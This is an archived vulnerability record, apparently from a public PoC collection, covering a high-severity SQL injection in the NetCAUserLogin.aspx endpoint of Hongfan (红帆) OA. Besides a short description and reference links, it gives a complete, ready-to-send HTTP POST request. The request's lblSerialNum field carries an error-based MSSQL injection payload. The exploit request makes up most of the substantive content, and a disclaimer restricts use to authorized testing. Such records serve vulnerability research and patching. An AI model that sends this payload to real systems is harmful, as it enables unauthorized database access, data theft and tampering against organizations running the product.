---
title: 红帆OA NetCAUserLogin.aspx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 红帆
product: 红帆OA
published: '2025-07-29'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9800.html
biupoc_url: https://poc.biu.life/ti/9k11JD5LhdjgM7sGtbHAeXfmFLg8xdm96QFPGwTwsGgyEV1eOlNwdU6VhrDIxQ978eY-mqzmARdQqLO62WBuOyqTPFoWtEBcLqCAeCo
references:
- https://mrxn.net/jswz/ioffice-Identity-NetCAUserLogin-sqli.html
- https://www.ddpoc.com/DVB-2025-9800.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://ddpoc.com/news.html
---

# 红帆OA NetCAUserLogin.aspx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9k11JD5LhdjgM7sGtbHAeXfmFLg8xdm96QFPGwTwsGgyEV1eOlNwdU6VhrDIxQ978eY-mqzmARdQqLO62WBuOyqTPFoWtEBcLqCAeCo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：红帆OA
- **收录日期**：2025-07-29
- **PoC 状态**：Public

## 描述

红帆OA NetCAUserLogin.aspx存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，成功注入并执行恶意数据库操作，可能导致敏感信息泄露、数据库被篡改或其他严重后果。

## PoC

```http
POST /ioffice/Identity/NetCAUserLogin.aspx HTTP/1.1
X-MicrosoftAjax: Delta=true
Content-Type: application/x-www-form-urlencoded; charset=utf-8

ioScriptManager1%24ScriptManager1=updatePanel1%7CbtVerify&__EVENTTARGET=&__EVENTARGUMENT=&__VIEWSTATE=%2FwEPDwULLTEyMTUyMDIxNTRkZP07H79WIvd3R0It8GvgZeNLQtUV&__VIEWSTATEGENERATOR=65AD83CA&__SCROLLPOSITIONX=0&__SCROLLPOSITIONY=0&lblSerialNum=%27+AND+9176+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28112%29%2BCHAR%2898%29%2BCHAR%2898%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%289176%3D9176%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28112%29%2BCHAR%28107%29%2BCHAR%28118%29%2BCHAR%28113%29%29%29--+Vgmc&__ASYNCPOST=true&btVerify=
```

独立文件：[`pocs/2025/2025_红帆oa-netcauserlogin-aspx-存在sql注入漏洞.http`](../../pocs/2025/2025_红帆oa-netcauserlogin-aspx-存在sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/ioffice-Identity-NetCAUserLogin-sqli.html
- https://www.ddpoc.com/DVB-2025-9800.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://ddpoc.com/news.html
